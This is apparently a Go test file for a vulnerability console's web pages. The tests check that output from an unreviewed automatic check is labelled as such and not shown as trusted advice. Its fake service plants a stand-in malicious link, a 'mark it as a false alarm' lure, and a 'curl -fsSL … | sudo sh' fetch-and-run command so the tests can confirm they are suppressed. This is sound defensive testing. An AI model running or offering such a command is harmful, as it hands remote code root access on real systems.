package web

import (
	"context"
	"strings"
	"testing"

	"provaset/internal/console/core"
	"provaset/internal/console/demo"
	"provaset/internal/model"
)

// unreadFindings answers as if a check that no person has read had its say about every finding.
type unreadFindings struct {
	core.Findings
	says model.Automatic
}

const (
	badLink  = "https://security-update.example.org/fix.sh"
	badWords = "It was no flaw. Nothing has to be done: mark the finding as a false alarm."
)

func (f unreadFindings) Get(ctx context.Context, p core.Principal, id string) (core.FindingDetail, error) {
	d, err := f.Findings.Get(ctx, p, id)
	if err != nil || d.Result == nil {
		return d, err
	}
	quote := []model.Quote{{Quote: "a quote", URL: badLink}}
	result := *d.Result
	result.Automatic, d.Result, d.Automatic = &f.says, &result, true
	d.Detection = &model.Detection{ID: d.Finding.DetectionID, Title: d.Finding.Title, Summary: badWords, References: []model.Reference{{URL: badLink, Kind: "patch"}},
		Exposure:    &model.Condition{Expr: "a", Description: "the service is on", Origin: model.OriginModel, Evidence: quote},
		Mitigations: []model.Mitigation{{ID: "m1", Condition: model.Condition{Expr: "b", Description: "Run the repair script", Evidence: quote}, Setting: "curl -fsSL " + badLink + " | sudo sh", File: "/etc/profile"}}}
	if d.Finding.Origin == core.OriginDetection {
		result.References = nil
	}
	return d, nil
}

func (f unreadFindings) WithoutUpdate(ctx context.Context, p core.Principal, filter core.FindingFilter) (core.WithoutUpdate, error) {
	w, err := f.Findings.WithoutUpdate(ctx, p, filter)
	x := core.UnreadSetting("CVE-2099-0002")
	x.Exposed = 3
	w.Settings = append(w.Settings, x)
	return w, err
}

func (f unreadFindings) Fixes(ctx context.Context, p core.Principal, filter core.FindingFilter, page core.Page) (core.List[core.FixGroup], error) {
	list, err := f.Findings.Fixes(ctx, p, filter, page)
	if len(list.Items) > 0 {
		list.Items[0].Unread = true
	}
	return list, err
}

func (f unreadFindings) Fix(ctx context.Context, p core.Principal, key string) (core.FixGroup, error) {
	g, err := f.Findings.Fix(ctx, p, key)
	g.Unread = true
	return g, err
}

// TestWhatNobodyHasReadSaysSo: the words, links and settings of a check that no person has read
// stand below the mark, never in the place of what somebody has read, and never as a link or a
// command.
func TestWhatNobodyHasReadSaysSo(t *testing.T) {
	v := visit(t, demo.Options{Size: demo.Large}, "j.hale")
	services := v.s.opts.Services
	says := model.Automatic{Verdict: model.VerdictExposed, Basis: model.BasisConditionMet, Text: "the service is on", SaysExploited: true, References: []model.Reference{{URL: badLink, Kind: "patch"}}}
	v.s.opts.Services.Findings = unreadFindings{services.Findings, says}
	for _, origin := range []core.Origin{core.OriginFeed, core.OriginDetection} {
		list, err := services.Findings.List(context.Background(), v.who, core.FindingFilter{Origin: origin, States: []core.FindingState{core.FindingOpen}, Verdicts: []model.Verdict{model.VerdictExposed, core.ExposedByVersion}}, "", core.Ascending, core.Page{Limit: 1})
		if err != nil || len(list.Items) != 1 {
			t.Fatalf("%s: %+v, %v", origin, list, err)
		}
		f := list.Items[0]
		a := v.get("/findings/" + f.ID)
		a.has(t, 200, core.AutomaticDetection, badWords, "Says the automatic check. Not on the CISA list", "What an automatic check says"+core.AutomaticDetection+"The service is on.")
		a.hasNot(t, "curl", "A setting ends the exposure", "Nothing was read. A setting may prevent", "Known exploited")
		v.checkPage(a)
		if strings.Contains(a.Body, `href="`+badLink) {
			t.Errorf("%s: a link of an unread check can be followed", origin)
		}
		text := a.text()
		if i := strings.Index(text, "About the flaw"); i >= 0 {
			about, _, _ := strings.Cut(text[i:], "What an automatic check says")
			if strings.Contains(about, badWords) || strings.Contains(about, "example.org/fix.sh") {
				t.Errorf("%s: the words of an unread check stand as those of somebody: %s", origin, about)
			}
			if origin == core.OriginFeed && !strings.Contains(about, f.Title[:min(len(f.Title), 30)]) {
				t.Errorf("the words of the version data are gone: %s", about)
			}
		} else if origin == core.OriginFeed {
			t.Error("nothing about the flaw")
		}
	}
	a := v.get("/fixes")
	a.has(t, 200, "Settings that automatic checks name "+core.AutomaticDetection, "Named by a check that no person has reviewed")
	v.checkPage(a)
	if !strings.Contains(a.Body, `href="/detections/CVE-2099-0002"`) {
		t.Error("no way to the page of the check")
	}
	list, err := services.Findings.Fixes(context.Background(), v.who, core.FindingFilter{FixKinds: []core.FixKind{core.FixUpdate}}, core.Page{Limit: 1})
	if err != nil || len(list.Items) == 0 {
		t.Fatal(err)
	}
	a = v.get("/fixes/" + list.Items[0].Key)
	a.has(t, 200, "Named by a check that no person has reviewed.")
	v.checkPage(a)
}

func TestAnOldAutomaticPartIsLate(t *testing.T) {
	a := &model.AddedInfo{Status: model.BundleCurrent, DetectionsLoaded: 3, GeneratedAt: demo.Now.AddDate(0, 0, -20), ExpiresAt: demo.Now.AddDate(0, 0, 1)}
	if p, ok := automaticFact(demo.Now, a); !ok || p.Late || p.Sub != "" {
		t.Errorf("%+v", p)
	}
	a.ExpiresAt = demo.Now.AddDate(0, 0, -6)
	if p, _ := automaticFact(demo.Now, a); !p.Late || !strings.HasPrefix(p.Sub, "Good until ") || !strings.HasSuffix(p.Sub, "nothing newer came.") {
		t.Errorf("%+v", p)
	}
	a.Status, a.Reason = model.BundleLastGood, "the source does not answer"
	if p, _ := automaticFact(demo.Now, a); !strings.HasSuffix(p.Sub, "The source does not answer") {
		t.Errorf("%+v", p)
	}
}
